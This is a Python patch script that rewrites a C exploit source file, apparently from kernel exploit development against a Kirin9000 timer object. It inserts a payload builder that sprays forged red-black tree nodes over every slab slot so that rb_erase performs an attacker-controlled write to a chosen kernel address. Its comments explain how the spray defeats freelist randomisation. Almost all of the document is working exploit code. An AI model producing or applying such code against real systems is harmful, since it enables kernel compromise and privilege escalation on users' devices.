p = r'E:\Kirin9000-43499\work\timer-98260\src\timer98260.c'
s = open(p, encoding='utf-8').read()

start = s.index('static uint64_t g_poison;')
end = s.index('static int g_spray_n;')
new = '''static uint64_t g_poison;   /* non-zero: fill everything except the grid with it */

static void put64(unsigned char *buf, size_t len, size_t off, uint64_t v)
{
    if (off + 8 <= len)
        memcpy(buf + off, &v, 8);
}

/* The fake node needs exactly three qwords at slab-relative offset
 *   node + 0x00 = 0   (pc: red, parent NULL -> no WARN, rb_next() = NULL)
 *   node + 0x08 = 0   (rb_right: selects the "child is rb_left" erase arm)
 *   node + 0x10 = T   (rb_left: rb_erase performs *(u64 *)T = pc)
 * and we emit the grid for all 29 slots so neither SLAB_FREELIST_RANDOM nor the
 * two 4 KiB halves of the slab matter.  When the buffer is smaller than the
 * 8 KiB slab (4 KiB anon page, 7872-byte skb data area) the position is also
 * emitted modulo the buffer length so that either half is covered. */
static void build_payload(unsigned char *buf, size_t len, uint64_t target)
{
    if (g_poison) {
        for (size_t o = 0; o + 8 <= len; o += 8)
            memcpy(buf + o, &g_poison, 8);
    } else {
        memset(buf, 0, len);
    }
    for (int k = 0; k < TIMER_OBJS_PER_SLAB; k++) {
        size_t node = TIMER_NODE_OFF + (size_t)k * TIMER_STRIDE;
        size_t offs[2];
        int n = 0;

        offs[n++] = node;
        if (len <= PAGE && (node & (PAGE - 1)) != node)
            offs[n++] = node & (PAGE - 1);
        for (int i = 0; i < n; i++) {
            put64(buf, len, offs[i] + 0x00, 0);
            put64(buf, len, offs[i] + 0x08, 0);
            put64(buf, len, offs[i] + 0x10, target);
        }
    }
}

'''
s = s[:start] + new + s[end:]
open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('patched')
